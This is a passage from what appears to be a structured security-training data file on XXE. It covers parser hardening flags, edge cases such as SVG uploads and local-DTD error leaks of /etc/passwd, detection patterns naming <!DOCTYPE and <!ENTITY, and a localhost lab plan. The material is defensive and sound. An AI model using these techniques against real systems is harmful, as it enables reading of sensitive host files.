        title: "Java TransformerFactory and SchemaFactory have separate flags",
        detail:
          "Hardening DocumentBuilderFactory does not protect XMLInputFactory (StAX), TransformerFactory, or Validator; each factory requires explicit ACCESS_EXTERNAL_DTD='' and ACCESS_EXTERNAL_STYLESHEET='' hardening.",
        example:
          "Locking down `DocumentBuilderFactory` leaves `TransformerFactory` and `SchemaFactory` exposed unless `ACCESS_EXTERNAL_DTD` and `ACCESS_EXTERNAL_STYLESHEET` are set to `\"\"`.",
      },
    ],
    edgeCases: [
      {
        title: "XXE Inside Uploaded SVG, XLSX, or DOCX Files",
        scenario:
          "An application accepts no XML API endpoints, yet lets users upload .svg avatars or .xlsx spreadsheets parsed by Apache POI / Batik / ImageMagick with DTDs enabled.",
        mitigation:
          "Configure upload processors with DTDs disabled (e.g., modern Apache POI defaults, hardened Batik/Inkscape sandboxing) or convert untrusted SVGs via isolated Firecracker/gVisor workers.",
        example:
          "Upload pipelines parsing `.svg` or `.xlsx` via `Batik` or `POI` trigger DTD parsing unless DTDs are disabled or processed inside a sandboxed worker.",
      },
      {
        title: "Local Error-Based XXE Without Outbound Network Egress",
        scenario:
          "Strict egress firewalls block outbound HTTP/DNS callbacks, yet an attacker redefines a parameter entity inside an existing local DTD file on the host (e.g., /usr/share/yelp/dtd/docbookx.dtd) to leak /etc/passwd inside an XML error message.",
        mitigation:
          "Disallow all DOCTYPE declarations outright rather than relying solely on egress firewalls, and return generic parse-failure errors.",
        example:
          "Egress firewalls alone do not stop local DTD error-based leaks; disallowing `DOCTYPE` completely and returning generic parse errors close the vector.",
      },
      {
        title: "SOAP and SAML Assertion Pre-Signature XXE",
        scenario:
          "A SAML SP parses incoming XML before validating the XML Digital Signature (XMLDSig), allowing XXE execution during initial DOM construction.",
        mitigation:
          "Hardening the underlying XML parser with disallow-doctype-decl=true must occur prior to SAML signature verification.",
        example:
          "Because `SAML` libraries parse XML before verifying `XMLDSig`, `disallow-doctype-decl=true` must be configured before signature validation.",
      },
    ],
    detection: [
      {
        source: "WAF / reverse proxy logs",
        signal:
          "XML API requests or `.svg`/`.xml` uploads containing `<!DOCTYPE`, `<!ENTITY`, `SYSTEM`, or `xi:include` declarations.",
        example:
          "Edge logs flag XML requests or `.svg` uploads containing `<!DOCTYPE`, `<!ENTITY`, or `xi:include` declarations.",
      },
      {
        source: "Application parser error logs",
        signal:
          "Bursts of `SAXParseException` (`DOCTYPE is disallowed`) or entity-expansion limit errors clustered on XML or document-upload routes.",
        example:
          "Parser telemetry alerts on clustered `SAXParseException` events reporting disallowed `DOCTYPE` declarations or entity-expansion limits.",
      },
      {
        source: "Host / egress network telemetry",
        signal:
          "Unexpected outbound HTTP/DNS connections or sensitive file-read attempts originating from XML or document-processing worker processes.",
        example:
          "Runtime telemetry alerts when an XML or document-processing worker opens unexpected outbound `HTTP`/`DNS` sockets or reads sensitive host paths.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Run a local Java or Python XML/SVG upload test service on `localhost` alongside PortSwigger XXE labs to compare vulnerable default parsers against hardened `DocumentBuilderFactory` and `defusedxml`.",
      tools: ["Burp Suite + Collaborator", "XXEinjector", "Semgrep", "Python defusedxml"],
      verificationSteps: [
        "Verify a local canary file is resolved by an unhardened parser and blocked immediately once `disallow-doctype-decl` is enabled.",
        "Submit an `<xi:include>` element inside a SOAP/XML body before and after disabling `XIncludeAware`, confirming the hardened parser ignores or rejects it.",
        "Send a nested-entity (Billion Laughs) test document to the hardened parser and verify instant rejection with minimal CPU/memory usage.",
        "Upload a crafted `.svg` file containing a `<!DOCTYPE` declaration to confirm non-`.xml` document processors enforce the same parser hardening.",
      ],
    },
    relatedIds: [13, 14, 16, 81],
  },
];
